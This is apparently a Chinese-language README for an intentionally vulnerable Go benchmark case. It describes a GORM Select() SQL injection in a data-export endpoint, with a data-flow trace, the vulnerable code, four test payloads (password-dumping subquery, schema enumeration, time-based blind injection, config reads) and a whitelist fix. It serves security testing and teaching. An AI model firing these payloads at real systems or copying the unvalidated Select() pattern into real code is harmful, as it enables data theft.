# SQLInjection07 - GORM Select() 注入（无防护）

## 漏洞概述

| 属性 | 值 |
|-----|---|
| 漏洞类型 | SQL 注入 |
| 防护状态 | 无防护 |
| 业务场景 | 数据导出 |
| Sink 方法 | GORM `Select()` |
| 端口 | 8084 |

## 数据流

```
GET /api/export/records?fields=id,name,email
    ↓
internal/handler/export_controller.go  (SOURCE：直接提取 fields 参数，无验证)
    ↓ fields 直接透传
internal/service/export_service.go     (PROPAGATION：无任何过滤)
    ↓ fields 直接透传
internal/repository/export_repository.go
    ↓ db.Select(fields).Find(&results)  [SINK]
```

## 核心漏洞

GORM 的 `Select()` 方法接受字符串参数时**不进行参数化处理**，用户可以通过 `fields` 参数注入任意 SQL 表达式：

```go
// VULNERABLE - fields 直接来自用户输入
er.db.Model(&model.ExportRecord{}).Select(fields).Find(&results)
```

当 `fields = "id,(SELECT GROUP_CONCAT(password) FROM users) as leaked"` 时生成：
```sql
SELECT id,(SELECT GROUP_CONCAT(password) FROM users) as leaked
FROM export_records
```

## 注入点

| 参数 | 位置 | 注入类型 |
|-----|------|---------|
| `fields` | `Select()` 方法 | 子查询注入、信息泄露 |

## 测试 Payload

```bash
# 1. 子查询注入 - 读取用户密码
GET /api/export/records?fields=id,(SELECT GROUP_CONCAT(password) FROM users) as leaked

# 2. 读取数据库元数据
GET /api/export/records?fields=id,(SELECT table_name FROM information_schema.tables LIMIT 1) as t

# 3. 时间盲注
GET /api/export/records?fields=id,SLEEP(5),username

# 4. 读取配置
GET /api/export/records?fields=id,(SELECT @@version) as ver,(SELECT @@datadir) as dir
```

## 修复建议

使用字段白名单，只允许合法的列名：

```go
// 正确做法：字段白名单
allowedFields := map[string]bool{
    "id": true, "username": true, "email": true,
    "department": true, "created_at": true,
}

fieldList := strings.Split(fields, ",")
for _, f := range fieldList {
    f = strings.TrimSpace(f)
    if !allowedFields[f] {
        return nil, errors.New("invalid field: " + f)
    }
}

// 使用验证后的字段列表
db.Select(strings.Join(validatedFields, ",")).Find(&results)
```
